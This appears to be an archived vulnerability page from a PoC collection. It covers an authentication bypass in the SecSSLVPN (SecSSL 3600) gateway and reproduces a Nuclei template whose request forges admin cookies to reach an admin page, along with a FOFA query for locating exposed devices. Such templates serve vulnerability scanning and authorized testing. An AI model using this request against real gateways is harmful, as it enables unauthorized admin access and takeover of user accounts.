---
title: 'secsslvpn-auth-bypass: Secure Access Gateway SecSSLVPN - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Secure Access Gateway SecSSLVPN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/qax/secsslvpn-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/VgwRm-xi4oJXFxB58m0Np9bR0_iXNajNcKsKjvGRFVKA4vyiV-IorGTKDtNyqM5nYzaRo2db1A35nJJJLj5i4b9yHkKV4hUI0L_-US0IkFSJJH10kvYtOWpY1o-ADYzJ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/qax/secsslvpn-auth-bypass.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/121573780
---

# secsslvpn-auth-bypass: Secure Access Gateway SecSSLVPN - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VgwRm-xi4oJXFxB58m0Np9bR0_iXNajNcKsKjvGRFVKA4vyiV-IorGTKDtNyqM5nYzaRo2db1A35nJJJLj5i4b9yHkKV4hUI0L_-US0IkFSJJH10kvYtOWpY1o-ADYzJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Secure Access Gateway SecSSLVPN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Secure Access Gateway SecSSL 3600 secure access gateway system has an unauthorized access vulnerability. An attacker can obtain the user list and modify the user account password through the vulnerability.

## PoC

```yaml
id: secsslvpn-auth-bypass

info:
  name: Secure Access Gateway SecSSLVPN - Authentication Bypass
  author: SleepingBag945
  severity: high
  description: |
    The Secure Access Gateway SecSSL 3600 secure access gateway system has an unauthorized access vulnerability. An attacker can obtain the user list and modify the user account password through the vulnerability.
  reference:
    - https://mp.weixin.qq.com/s/BlXK_EB6ImceX83MIJGKsA
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/iot/%E5%A5%87%E5%AE%89%E4%BF%A1/%E7%BD%91%E7%A5%9E%20SecSSL%203600%E5%AE%89%E5%85%A8%E6%8E%A5%E5%85%A5%E7%BD%91%E5%85%B3%E7%B3%BB%E7%BB%9F%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.md
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="安全接入网关SecSSLVPN"
  tags: secsslvpn,auth-bypass,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/admin/group/x_group.php?id=1"

    headers:
      Cookie: admin_id=1; gw_admin_ticket=1;

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "group_action.php"
          - "anonymous"
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 490a004630440220268b7edd0e48acca02c350ed396a838886764e20bbb85cffbb38936ff9f5153e0220757ebf2a7286771e4a8522817520f0d693bf3d268d6e7bb9d62ed83dd0c096ba:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_secsslvpn-auth-bypass-secure-access-gateway-secsslvpn-authentication-bypass.yaml`](../../pocs/2025/2025_secsslvpn-auth-bypass-secure-access-gateway-secsslvpn-authentication-bypass.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/qax/secsslvpn-auth-bypass.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/121573780
